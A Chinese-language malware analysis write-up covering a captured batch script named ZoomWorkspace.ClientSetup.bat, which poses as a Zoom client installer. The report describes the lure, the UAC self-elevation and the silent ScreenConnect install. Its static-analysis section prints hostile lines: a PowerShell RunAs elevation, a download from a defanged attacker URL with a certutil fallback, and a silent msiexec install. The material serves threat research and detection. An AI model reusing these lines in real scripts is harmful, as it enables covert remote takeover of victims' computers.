# [sample] Windows 2025-11 ScreenConnect 假 Zoom 会议客户端批处理下载器 ZoomWorkspace.ClientSetup.bat（残留构建模板与自提权实样）

* **攻击类型**：高危权限诱导 · 商业远程监控与管理（RMM）工具滥用（伪装 Zoom 客户端的批处理自提权静默下载器）
* **活跃时间与地区**：2025-11-19 捕获（MalwareBazaar 在野样本池） · 活跃地区、发案数与涉案金额未在单包样本档案中披露
* **涉事软件与样本**：伪装主题「Zoom 会议客户端（文件名 `ZoomWorkspace.ClientSetup.bat`、控制台输出 `Downloading Zoomworkplace...`）」；滥用商业 RMM 软件 `ConnectWise ScreenConnect / Control`（`ScreenConnect.ClientSetup.msi`）；原始样本名 `ZoomWorkspace.ClientSetup.bat`（`1,787` 字节，Windows 批处理脚本）；情报标签 `ScreenConnect`；远控安装包下载 URL `hxxps://eazmilez[.]top/Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest`；SHA-256 `0e4f30b737ba230c6f2068edc47e7da75f8814fd63e8674f150b1bf1ff70984e`（本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/ScreenConnect-ZoomTemplate-BAT_0e4f30b737ba_0e4f30b737ba230c6f2068edc47e7da75f8814fd63e8674f150b1bf1ff70984e.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/ScreenConnect-ZoomTemplate-BAT_0e4f30b737ba230c.bat`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：以 Zoom 会议客户端名义投递引流

* **行为序列与强迫交互**：
  1. 攻击者使用地下黑产工具箱提供的现成 ScreenConnect 部署脚本模板，将 `SC_MSI_URL` 变量替换为自身控制端的安装直链，并将脚本命名为 `ZoomWorkspace.ClientSetup.bat`。
  2. 攻击者以加入在线会议或更新安装 Zoom 会议客户端为借口，诱导目标用户在 Windows 终端下载并运行该批处理脚本。
* **真实诱骗原话 / 界面文案**：原文未披露外部钓鱼页或聊天沟通的逐字话术；样本投递文件名直接伪装为 `ZoomWorkspace.ClientSetup.bat`。

![阶段 1 实景（机制参照）：Windows 端带外远程协助与会议客户端支持引导场景参照（画面为 Windows Quick Assist 窗口「Get help」，说明 "Let someone you trust view your screen or take control of your PC."，包含「Security code from assistant」输入框与「Submit」按钮，用于参照带外沟通引导用户运行远控安装工具的前置环节）](../../assets/samples/windows/ref_lab_win_remote_assist_step1_code.png)

#### 阶段 2：批处理自检权限并触发 RunAs 管理员 UAC 提权确认

* **行为序列与强迫交互**：
  1. 受害者双击运行 `ZoomWorkspace.ClientSetup.bat` 后，脚本首先执行 `net session` 检测当前是否具备管理员权限。
  2. 若当前为标准用户权限，脚本在终端窗口打印提示并调用 PowerShell 以 `-Verb RunAs` 重新拉起自身，触发 Windows 安全桌面用户账户控制（UAC）弹窗，诱导受害者点击「Yes」授予管理员权限。
* **真实诱骗原话 / 界面文案**：

> **【批处理脚本控制台欺骗提示文本（本地实样提取）】**
> * `"Requesting Administrator rights..."`（直译：“正在请求管理员权限……”）

![阶段 2 实景（机制参照）：Windows 11 用户账户控制（UAC）未知发布者提权确认弹窗参照（画面显示黄色标题栏提示 "Do you want to allow this app from an unknown publisher to make changes to your device?"，"Publisher: Unknown"，含管理员凭据输入区与 Yes / No 按钮，对照批处理脚本通过 `RunAs` 拉起提权请求时的系统拦截画面）](../../assets/samples/windows/ref_official_win11_uac_unsigned_warning.png)

#### 阶段 3：伪装 Zoom 下载提示并双通道静默安装 ScreenConnect

* **行为序列与强迫交互**：
  1. 获得管理员权限后，脚本在控制台向受害者打印 `"Downloading Zoomworkplace..."` 进行掩护，同时在 `%TEMP%\SCInstall\` 目录准备下载路径。
  2. 脚本优先调用 PowerShell `Invoke-WebRequest`（强制 TLS 1.2）从 `eazmilez[.]top` 拉取 `ScreenConnect.ClientSetup.msi`（携带 `?e=Access&y=Guest` 无人值守参数）；若 PowerShell 下载失败，则自动回退使用系统自带工具 `certutil -urlcache -split -f` 完成下载。
  3. 下载成功后，脚本调用 `msiexec.exe` 配合 `/qn /norestart` 参数在后台完全静默安装 `ScreenConnect` 客户端，并将安装日志写入 `%TEMP%\SCInstall\ScreenConnectInstall.log`。
* **真实诱骗原话 / 界面文案**：

> **【批处理脚本控制台欺骗与状态输出文本（本地实样提取）】**
> * `"Downloading Zoomworkplace..."`（直译：“正在下载 Zoomworkplace……”）
> * `"Installing silently..."`（直译：“正在静默安装……”）
> * `"SUCCESS: ScreenConnect/Control agent installed. Log at \"%MSILOG%\""`（直译：“成功：ScreenConnect/Control 代理已安装。日志位于 ……”）

#### 阶段 4：ScreenConnect 代理上线与 SYSTEM 级持久远控

* **行为序列与强迫交互**：
  1. 由于安装包通过 `?e=Access&y=Guest` 配置为无人值守访问模式，安装完成后目标主机立即在攻击者的 ScreenConnect 控制面板上线。
  2. 攻击者借此获得 SYSTEM 级持久远控权限，可随时接管桌面、传输文件及下发系统命令。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 4 实景（机制参照）：商业 RMM 远程运维接管控制台机制参照（画面为 SimpleHelp 6.0 技师端控制台，非 ConnectWise ScreenConnect 专属面板；左侧显示设备树，中部展示目标 `Windows 11` 终端在线状态及实时桌面缩略图，底部展示 CPU 55% 与内存 89% 状态监控，参照无人值守 RMM 客户端静默安装后攻击者获得的远程控屏视角）](../../assets/samples/windows/official_rmm_simplehelp_ui.png)

---

### 真实样本静态逆向与代码对抗特征

* **脚本基础特征与黑产模板痕迹**：
  * 本地落盘样本为纯文本 Windows 批处理脚本，大小 `1,787` 字节（共 `51` 行，`printable_ratio = 1.0`）。
  * 脚本第 4 行完整保留了地下工具作者留给下游操作者的模板配置注释及硬编码目标 URL（已去活）：
    ```bat
    :: ====== EDIT THIS: paste the MSI URL you built in ScreenConnect/Control ======
    set "SC_MSI_URL=hxxps://eazmilez[.]top/Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest"
    ```
* **关键执行流与静默部署指标**：
  * **权限校验与自提权**：通过 `>nul 2>&1 net session` 判断管理员上下文，非管理员时调用 `powershell -NoProfile -ExecutionPolicy Bypass -Command "Start-Process '%~f0' -Verb RunAs"` 触发 UAC 提权。
  * **双通道下载回退机制**：先通过 PowerShell `Invoke-WebRequest -UseBasicParsing`（`SecurityProtocol = Tls12`）下载，失败后回退执行 `certutil -urlcache -split -f "%SC_MSI_URL%" "%MSI%"` 落地至 `%TEMP%\SCInstall\ScreenConnect.ClientSetup.msi`。
  * **无界面静默安装**：执行 `msiexec.exe /i "%MSI%" /qn /norestart /l*v "%MSILOG%"`，结合控制台伪装提示 `echo Downloading Zoomworkplace...` 构成典型的「假会议客户端话术 + 双活离地工具（LOLBins）下载 + 静默商业 RMM 驻留」检测特征。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本篇源自 MalwareBazaar 捕获样本之本地静态逆向与归档分析；关联背景事件参见同目录档案 `[事件] 报税季假冒IRS税务文档预览页诱导点击下载运行预配置ScreenConnect远控.md`）
* **真实下载样本**：
  * 来源池：`live_malwarebazaar`（捕获日期：`2025-11-19`；情报标签：`ScreenConnect`；SHA-256：`0e4f30b737ba230c6f2068edc47e7da75f8814fd63e8674f150b1bf1ff70984e`）
  * 样本总库归档路径：[ScreenConnect-ZoomTemplate-BAT_0e4f30b737ba.zip](file:///C:/my_huawei/端安全检测智能体/样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/ScreenConnect-ZoomTemplate-BAT_0e4f30b737ba_0e4f30b737ba230c6f2068edc47e7da75f8814fd63e8674f150b1bf1ff70984e.zip)
  * 样本总库载荷路径：[ScreenConnect-ZoomTemplate-BAT_0e4f30b737ba230c.bat](file:///C:/my_huawei/端安全检测智能体/样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/ScreenConnect-ZoomTemplate-BAT_0e4f30b737ba230c.bat)
  * 语料库解压路径：[0e4f30b737ba230c6f2068edc47e7da75f8814fd63e8674f150b1bf1ff70984e.bat](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/0e4f30b737ba230c/0e4f30b737ba230c6f2068edc47e7da75f8814fd63e8674f150b1bf1ff70984e.bat)
